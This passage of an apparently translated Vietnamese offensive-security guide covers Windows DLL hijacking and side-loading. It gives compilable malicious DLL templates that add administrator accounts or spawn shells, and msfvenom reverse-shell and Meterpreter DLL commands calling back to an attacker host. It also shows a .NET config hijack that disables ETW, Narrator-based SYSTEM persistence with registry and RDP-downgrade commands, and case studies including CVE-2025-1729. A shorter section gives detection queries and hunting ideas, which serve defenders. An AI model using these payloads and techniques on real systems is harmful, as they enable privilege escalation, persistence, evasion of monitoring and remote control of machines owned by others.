    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Ví dụ sử dụng trong thực tế
- Đặt một xmllite.dll độc hại (có export các hàm bắt buộc hoặc làm proxy chuyển tiếp đến DLL thật) trong thư mục DllPath của bạn.
- Khởi chạy một tệp nhị phân đã ký mà bạn biết là tìm xmllite.dll theo tên bằng kỹ thuật trên. Trình tải phân giải import thông qua DllPath được cung cấp và side-load DLL của bạn.

Kỹ thuật này đã được ghi nhận ngoài thực tế trong các chuỗi side-loading nhiều giai đoạn: trình khởi chạy ban đầu thả một DLL trợ giúp, sau đó DLL này tạo một tệp nhị phân do Microsoft ký, có thể bị chiếm quyền, với DllPath tùy chỉnh để buộc tải DLL của kẻ tấn công từ thư mục trung chuyển.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Chiếm quyền AppDomainManager của .NET thông qua `.exe.config`

Với các mục tiêu **.NET Framework** , có thể thực hiện side-loading **trước `Main()`** mà không cần vá bộ nhớ bằng cách lợi dụng tệp **`.exe.config`** nằm cạnh ứng dụng. Thay vì chỉ dựa vào thứ tự tìm kiếm DLL của Win32, kẻ tấn công đặt một EXE .NET hợp pháp cạnh một tệp cấu hình độc hại và một hoặc nhiều assembly do kẻ tấn công kiểm soát.

Cách thức hoạt động của chuỗi:<sup>[[15]](#references)[[22]](#references)</sup>
1. EXE máy chủ khởi chạy và **CLR đọc `<exe>.config`**.
2. Tệp cấu hình thiết lập **`<appDomainManagerAssembly>`** và **`<appDomainManagerType>`** để runtime khởi tạo một `AppDomainManager` do kẻ tấn công kiểm soát.
3. Trình quản lý độc hại có được **quyền thực thi trước `Main()`** bên trong tiến trình máy chủ đáng tin cậy.
4. Cùng tệp cấu hình đó có thể buộc CLR ưu tiên phân giải các assembly cục bộ (ví dụ `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) và làm suy yếu việc xác thực/ghi nhận đo từ xa của runtime mà không cần vá nội tuyến.

Kiểu hình hoạt động theo chiến dịch (cách lồng ghép chính xác có thể khác nhau tùy chỉ thị / phiên bản CLR):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Vì sao cách này hữu ích:
- **`<probing privatePath="."/>`** giữ việc phân giải assembly trong thư mục ứng dụng, biến thư mục này thành một bề mặt sideloading dễ đoán.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** chuyển việc thực thi sang mã của kẻ tấn công trong quá trình khởi tạo CLR, trước khi logic ứng dụng hợp pháp chạy.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** có thể cho phép ứng dụng toàn quyền tải assembly chưa ký hoặc bị sửa đổi mà không gặp lỗi xác thực strong-name.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** ngăn chuyển hướng theo chính sách của nhà phát hành sang các assembly mới hơn.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** giúp việc chọn runtime có tính xác định cao hơn.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** đặc biệt đáng chú ý vì **CLR vô hiệu hóa khả năng hiển thị ETW của chính nó** thông qua cấu hình, thay vì để implant vá `EtwEventWrite` trong bộ nhớ.

Kiểu hoạt động được ghi nhận trong các chiến dịch gần đây:
- Giai đoạn 1 thả `setup.exe`, `setup.exe.config` và các assembly cục bộ.
- Giai đoạn 2 sao chép chúng vào một thư mục **cập nhật trong AppData** trông có vẻ hợp lý, đổi tên máy chủ thành tên như `update.exe`, rồi khởi chạy lại thông qua một **tác vụ đã lên lịch**.
- Giai đoạn 3 xác minh ngữ cảnh thực thi (ví dụ tiến trình cha dự kiến là `svchost.exe` do Task Scheduler khởi chạy) trước khi tải DLL/export RAT cuối cùng.

Ý tưởng truy tìm:
- Các **tệp thực thi .NET** đã ký hoặc hợp pháp theo cách khác, chạy cùng các tệp **`.config`** đáng ngờ nằm bên cạnh trong những vị trí mà người dùng có thể ghi.
- Các tệp `.config` chứa **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`**, hoặc **`etwEnable enabled="false"`**.
- Các tác vụ đã lên lịch khởi chạy lại những tệp nhị phân cập nhật đã đổi tên từ **`%LOCALAPPDATA%`** hoặc các thư mục `\bin\update\` dành riêng cho ứng dụng.
- Chuỗi tiến trình cha/con trong đó một tác vụ đã lên lịch khởi chạy máy chủ .NET đáng tin cậy, rồi máy chủ này lập tức tải các assembly không thuộc nhà cung cấp từ chính thư mục của nó.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Ngoại lệ về thứ tự tìm kiếm DLL trong tài liệu Windows

Một số ngoại lệ đối với thứ tự tìm kiếm DLL tiêu chuẩn được ghi trong tài liệu Windows:

- Khi gặp **một DLL có cùng tên với DLL đã được tải vào bộ nhớ** , hệ thống bỏ qua quy trình tìm kiếm thông thường. Thay vào đó, hệ thống kiểm tra chuyển hướng và tệp kê khai trước khi mặc định sử dụng DLL đã có trong bộ nhớ. **Trong trường hợp này, hệ thống không tìm kiếm DLL**.
- Trong trường hợp DLL được nhận diện là **DLL đã biết** đối với phiên bản Windows hiện tại, hệ thống sẽ sử dụng phiên bản DLL đã biết của mình cùng với mọi DLL phụ thuộc, **bỏ qua quy trình tìm kiếm**. Khóa registry **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** chứa danh sách các DLL đã biết này.
- Nếu **DLL có các phần phụ thuộc**, các DLL phụ thuộc này sẽ được tìm kiếm như thể chúng chỉ được chỉ định bằng **tên mô-đun**, bất kể DLL ban đầu được xác định bằng đường dẫn đầy đủ hay không.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Leo thang đặc quyền

**Yêu cầu**:

- Xác định một tiến trình đang hoặc sẽ hoạt động với **đặc quyền khác** (di chuyển ngang hoặc di chuyển ngang sang hệ thống khác) và **thiếu một DLL**.
- Đảm bảo có **quyền ghi** vào bất kỳ **thư mục** nào mà **DLL** sẽ được **tìm kiếm**. Vị trí này có thể là thư mục chứa tệp thực thi hoặc một thư mục trong đường dẫn hệ thống.

Theo mặc định, những điều kiện tiên quyết này hiếm khi xảy ra: các tệp thực thi có đặc quyền thường không thiếu DLL phụ thuộc, và người dùng thông thường thường không thể ghi vào các thư mục trong đường dẫn tìm kiếm của hệ thống. Tuy nhiên, môi trường cấu hình sai vẫn có thể tạo ra cả hai điều kiện này.\
Nếu đáp ứng các yêu cầu, hãy xem dự án [UACME](https://github.com/hfiref0x/UACME). Mặc dù mục tiêu chính của dự án là vượt qua UAC, dự án có các PoC chiếm quyền DLL dành cho một số phiên bản Windows cụ thể, thường có thể điều chỉnh để dùng với thư mục có quyền ghi mà bạn tìm thấy.

Lưu ý rằng bạn có thể **kiểm tra quyền của mình trong một thư mục** bằng cách chạy:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

Và **kiểm tra quyền của tất cả thư mục trong PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Bạn cũng có thể kiểm tra các mục nhập của tệp thực thi và các mục xuất của DLL bằng cách chạy:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Để xem hướng dẫn đầy đủ về cách **lợi dụng việc chiếm quyền DLL để leo thang đặc quyền** khi có quyền ghi vào **thư mục trong System Path** , hãy xem:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Công cụ tự động

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)sẽ kiểm tra xem bạn có quyền ghi vào thư mục nào trong PATH hệ thống hay không.\
Các công cụ tự động hữu ích khác để phát hiện lỗ hổng này là **các hàm PowerSploit**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ và _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Ví dụ

Nếu tìm thấy một tình huống có thể khai thác, một trong những việc quan trọng nhất để khai thác thành công là **tạo một DLL xuất ít nhất tất cả các hàm mà tệp thực thi sẽ nhập từ DLL đó**. Dù sao, hãy lưu ý rằng chiếm quyền DLL rất hữu ích để [leo thang từ mức toàn vẹn Trung bình lên Cao **(vượt qua UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) hoặc từ[ **mức toàn vẹn Cao lên SYSTEM**](../index.html#from-high-integrity-to-system). Bạn có thể tìm thấy ví dụ về **cách tạo một DLL hợp lệ** trong nghiên cứu chiếm quyền DLL này, tập trung vào việc chiếm quyền DLL để thực thi: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows).\
Ngoài ra, trong **phần tiếp theo** bạn có thể tìm thấy một số **mã DLL cơ bản** có thể hữu ích làm **mẫu** hoặc để tạo **DLL có xuất các hàm không bắt buộc**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Tạo và biên dịch DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Ủy quyền DLL**

Về cơ bản, **DLL proxy** là DLL có khả năng **thực thi mã độc của bạn khi được tải** , đồng thời **cung cấp** và **hoạt động** như **dự kiến** bằng cách **chuyển tiếp mọi lệnh gọi đến thư viện thực**.

Với công cụ [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) hoặc [**Spartacus**](https://github.com/Accenture/Spartacus), bạn có thể **chỉ định một tệp thực thi và chọn thư viện** mà bạn muốn ủy quyền và **tạo một DLL proxy** , hoặc **chỉ định DLL** và **tạo một DLL proxy**.

### **Meterpreter**

**Lấy reverse shell (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Lấy Meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Tạo người dùng (x86, tôi không thấy phiên bản x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Của riêng bạn

Trong nhiều trường hợp, DLL bạn biên dịch phải **xuất mọi hàm được tiến trình mục tiêu nhập**. Nếu thiếu một hàm xuất bắt buộc, tệp nhị phân không thể phân giải hàm đó và khai thác sẽ thất bại.

<details>
<summary>Mẫu DLL C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Ví dụ DLL C++ có chức năng tạo người dùng</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>DLL C thay thế có điểm vào luồng</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>DLL NativeAOT với khởi tạo được kích hoạt khi xuất hàm

Một **thư viện dùng chung .NET NativeAOT độc lập** có thể được dùng làm DLL native được cài cắm mà không cần triển khai `DllMain` một cách tường minh. Xuất các phương thức C# tĩnh bằng `[UnmanagedCallersOnly(EntryPoint = "...")]`; khi máy chủ native gọi một trong các điểm vào do trình biên dịch tạo ra này, NativeAOT sẽ khởi tạo mô-đun và phương thức `[ModuleInitializer]` chạy trước phần thân C# được xuất. Đầu ra không yêu cầu cài đặt riêng môi trường chạy .NET.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLL vẫn cần có **tên hàm xuất và chữ ký tương thích ABI** mà máy chủ được chọn thực sự gọi. Các hàm giả lập tối thiểu có thể đủ để kích hoạt quá trình khởi tạo, nhưng thiếu hàm xuất có thể khiến việc tải thất bại và chữ ký không chính xác có thể làm hỏng lệnh gọi. Liệt kê các hàm nhập của máy chủ và xác thực kết quả bằng `dumpbin /exports payload.dll` trước khi đổi tên đầu ra thành tên phần phụ thuộc mà máy chủ mong đợi.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>DLL xuất hàm NativeAOT tối giản</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Cấu hình dự án thành thư viện dùng chung native Windows độc lập:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Đặt DLL đã đổi tên cạnh tệp thực thi dễ bị tấn công đã sao chép, rồi khởi chạy tiến trình chủ thông qua đường dẫn mã gọi hàm xuất tương thích. Cách tiếp cận bằng bộ khởi tạo này tránh đặt công việc phức tạp trực tiếp trong `DllMain`, nhưng các điều kiện tiên quyết để sideload vẫn không thay đổi: bộ nạp phải phân giải phần phụ thuộc theo tên, chọn thư mục ứng dụng, và không ưu tiên đáp ứng yêu cầu đó thông qua KnownDLLs, mô-đun đã được tải, chuyển hướng SxS hoặc các cờ `LOAD_LIBRARY_SEARCH_*` bị hạn chế.<sup>[[26]](#references)[[30]](#references)</sup>

Để xem các mẫu native thông thường, hãy tham khảo [Payload Windows C](../windows-c-payloads.md). Giai đoạn đầu được sideload sau đó có thể thực hiện [process hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), nhưng đó là một kỹ thuật chèn riêng biệt, không phải một phần của quá trình phân giải DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Phát hiện: Tải thư viện giả mạo DLL

Elastic Defend 9.5.0 bổ sung dữ liệu cho sự kiện tải thư viện bằng `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` khi tệp được tải không có chữ ký Microsoft và tên tệp trùng với danh mục tên DLL Windows/hệ thống được Elastic lưu trong bộ nhớ đệm. Cách này chuyển việc kiểm kê tên tệp, phân tích vị trí hệ thống và chữ ký sang cảm biến điểm cuối; do đó, EQL cốt lõi có thể được rút gọn thành:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Hãy xem dữ liệu bổ sung này là một điểm truy vết có giá trị cao, chứ không phải bằng chứng tự thân. Độ tin cậy tăng lên khi một tiến trình chủ có chữ ký tải DLL từ thư mục **người dùng có quyền ghi** của chính nó, DLL không có chữ ký/không đáng tin cậy, và `dll.Ext.relative_file_creation_time` cho thấy tệp được tạo ngay trước khi tải. Giới hạn ngoại lệ ở đúng tổ hợp nhà phát hành + tiến trình chủ + đường dẫn cài đặt; đừng loại trừ trên phạm vi toàn cục một tên DLL bị trùng, vì các trình cài đặt và ứng dụng hợp lệ có thể đi kèm thư viện riêng mang tên giống thư viện hệ thống.<sup>[[26]](#references)</sup>

Trên các cảm biến không có dữ liệu bổ sung đó, hãy mô phỏng hành vi bằng cách đối chiếu tên DLL bị trùng với đường dẫn tải không thuộc hệ thống, chữ ký Microsoft bị thiếu/không đáng tin cậy và khoảng thời gian ngắn từ lúc tạo tệp đến lúc tải. Việc này đòi hỏi duy trì danh mục tên DLL và đặt các ngoại lệ hẹp cho `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` cùng các đường dẫn triển khai đã được phê duyệt khác.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Nghiên cứu tình huống: Chiếm quyền DLL bản địa hóa TTS Narrator OneCore (Khả năng trợ năng/AT)

Narrator.exe trên Windows vẫn dò tìm một DLL bản địa hóa theo ngôn ngữ, có đường dẫn dễ đoán, khi khởi động; DLL này có thể bị chiếm quyền để thực thi mã tùy ý và duy trì sự hiện diện.<sup>[[7]](#references)</sup>

Thông tin chính
- Đường dẫn dò tìm (các bản dựng hiện tại): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Đường dẫn cũ (các bản dựng trước): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Nếu có DLL do kẻ tấn công kiểm soát và có quyền ghi tại đường dẫn OneCore, DLL đó sẽ được tải và `DllMain(DLL_PROCESS_ATTACH)` được thực thi. Không cần hàm xuất nào.

Khám phá bằng Procmon
- Bộ lọc: `Process Name is Narrator.exe` và `Operation is Load Image` hoặc `CreateFile`.
- Khởi động Narrator và quan sát lần thử tải từ đường dẫn nêu trên.

DLL tối giản
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Hoạt động kín đáo về OPSEC
- Một vụ chiếm quyền đơn giản sẽ phát âm/đánh dấu giao diện người dùng. Để hoạt động im lặng, khi gắn vào, hãy liệt kê các luồng của Narrator, mở luồng chính (`OpenThread(THREAD_SUSPEND_RESUME)`) rồi `SuspendThread` luồng đó; tiếp tục trên luồng của riêng bạn. Xem PoC để biết toàn bộ mã.<sup>[[8]](#references)</sup>

Kích hoạt và duy trì quyền truy cập thông qua cấu hình Accessibility
- Ngữ cảnh người dùng (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/HỆ THỐNG (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Với cấu hình trên, khi khởi chạy Narrator, DLL đã cài cắm sẽ được tải. Trên màn hình nền bảo mật (màn hình đăng nhập), nhấn CTRL+WIN+ENTER để khởi chạy Narrator; DLL của bạn sẽ thực thi với quyền SYSTEM trên màn hình nền bảo mật.

Thực thi với quyền SYSTEM do RDP kích hoạt (di chuyển ngang)
- Cho phép lớp bảo mật RDP cổ điển: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Kết nối RDP đến máy chủ, tại màn hình đăng nhập nhấn CTRL+WIN+ENTER để khởi chạy Narrator; DLL của bạn sẽ thực thi với quyền SYSTEM trên màn hình nền bảo mật.
- Việc thực thi sẽ dừng khi phiên RDP đóng—hãy tiêm/chuyển tiến trình ngay.

Tự mang Accessibility của riêng bạn (BYOA)
- Bạn có thể sao chép một mục đăng ký của công cụ Accessibility (AT) tích hợp sẵn (ví dụ: CursorIndicator), chỉnh sửa để trỏ đến tệp nhị phân/DLL tùy ý, nhập mục đó rồi đặt `configuration` thành tên AT đó. Cách này cho phép thực thi tùy ý thông qua khung Accessibility.

Ghi chú
- Ghi vào `%windir%\System32` và thay đổi các giá trị HKLM cần quyền quản trị viên.
- Toàn bộ logic tải trọng có thể nằm trong `DLL_PROCESS_ATTACH`; không cần export.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Nghiên cứu tình huống: CVE-2025-1729 - Leo thang đặc quyền bằng TPQMAssistant.exe

Tình huống này minh họa **chiếm quyền DLL Phantom** trong TrackPoint Quick Menu của Lenovo (`TPQMAssistant.exe`), được theo dõi dưới mã **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Chi tiết lỗ hổng

- **Thành phần**: `TPQMAssistant.exe` nằm tại `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Tác vụ đã lên lịch**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` chạy hằng ngày lúc 9:30 sáng trong ngữ cảnh của người dùng đã đăng nhập.
- **Quyền thư mục**: Có thể ghi bởi `CREATOR OWNER`, cho phép người dùng cục bộ thả các tệp tùy ý vào.
- **Hành vi tìm kiếm DLL**: Thử tải `hostfxr.dll` trước tiên từ thư mục làm việc của nó và ghi nhật ký "NAME NOT FOUND" nếu không tìm thấy, cho thấy thư mục cục bộ được ưu tiên khi tìm kiếm.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Triển khai khai thác

Kẻ tấn công có thể đặt một tệp DLL `hostfxr.dll` giả mạo có chứa mã độc vào cùng thư mục, khai thác việc thiếu DLL để thực thi mã trong ngữ cảnh của người dùng:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Luồng tấn công

1. Với tư cách người dùng tiêu chuẩn, thả `hostfxr.dll` vào `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Chờ tác vụ đã lên lịch chạy lúc 9:30 sáng trong ngữ cảnh của người dùng hiện tại.
3. Nếu quản trị viên đang đăng nhập khi tác vụ thực thi, DLL độc hại sẽ chạy trong phiên của quản trị viên với mức toàn vẹn trung bình.
4. Kết hợp các kỹ thuật vượt qua UAC tiêu chuẩn để nâng quyền từ mức toàn vẹn trung bình lên quyền SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Nghiên cứu tình huống: Trình thả MSI CustomAction + DLL side-loading qua máy chủ đã ký (wsc_proxy.exe)

Các tác nhân đe dọa thường kết hợp trình thả dựa trên MSI với DLL side-loading để thực thi tải trọng trong một tiến trình đáng tin cậy, đã được ký.<sup>[[10]](#references)</sup>

Tổng quan chuỗi tấn công
- Người dùng tải xuống MSI. Một CustomAction chạy âm thầm trong khi cài đặt bằng giao diện đồ họa (ví dụ: LaunchApplication hoặc một hành động VBScript), tái tạo giai đoạn tiếp theo từ tài nguyên nhúng.
- Trình thả ghi một tệp EXE hợp lệ, đã ký và một DLL độc hại vào cùng thư mục (cặp ví dụ: wsc_proxy.exe do Avast ký + wsc.dll do kẻ tấn công kiểm soát).
- Khi EXE đã ký được khởi chạy, thứ tự tìm kiếm DLL của Windows sẽ tải wsc.dll từ thư mục làm việc trước, thực thi mã của kẻ tấn công dưới một tiến trình cha đã ký (ATT&CK T1574.001).

Phân tích MSI (cần tìm gì)
- Bảng CustomAction:
  - Tìm các mục chạy tệp thực thi hoặc VBScript. Mẫu đáng ngờ: LaunchApplication thực thi một tệp nhúng ở chế độ nền.
  - Trong Orca (Microsoft Orca.exe), kiểm tra các bảng CustomAction, InstallExecuteSequence và Binary.
- Tải trọng nhúng/chia nhỏ trong CAB của MSI:
  - Trích xuất theo chế độ quản trị: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Hoặc dùng lessmsi: lessmsi x package.msi C:\out
  - Tìm nhiều mảnh nhỏ được ghép nối và giải mã bằng CustomAction VBScript. Luồng phổ biến:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Thực hành DLL side-loading với wsc_proxy.exe
- Thả hai tệp này vào cùng một thư mục:
  - wsc_proxy.exe: máy chủ hợp lệ, đã ký (Avast). Tiến trình này tìm cách tải wsc.dll theo tên từ thư mục chứa nó.
  - wsc.dll: DLL của kẻ tấn công. Nếu không cần xuất hàm cụ thể, DllMain là đủ; nếu không, hãy tạo DLL proxy và chuyển tiếp các hàm xuất cần thiết đến thư viện chính hãng, đồng thời chạy tải trọng trong DllMain.
- Tạo tải trọng DLL tối giản:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Đối với yêu cầu về hàm xuất, hãy dùng khung proxy (ví dụ: DLLirant/Spartacus) để tạo DLL chuyển tiếp đồng thời thực thi tải trọng của bạn.

- Kỹ thuật này dựa vào việc tệp nhị phân máy chủ phân giải tên DLL. Nếu máy chủ dùng đường dẫn tuyệt đối hoặc cờ tải an toàn (ví dụ: LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), việc chiếm quyền có thể thất bại.
- KnownDLLs, SxS và các bản xuất được chuyển tiếp có thể ảnh hưởng đến thứ tự ưu tiên, vì vậy cần cân nhắc chúng khi chọn tệp nhị phân máy chủ và tập hợp bản xuất.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Bộ ba tệp có chữ ký + tải trọng được mã hóa (nghiên cứu tình huống ShadowPad)

Check Point mô tả cách Ink Dragon triển khai ShadowPad bằng **bộ ba gồm ba tệp** để hòa lẫn vào phần mềm hợp pháp, đồng thời giữ tải trọng cốt lõi được mã hóa trên đĩa:<sup>[[12]](#references)</sup>

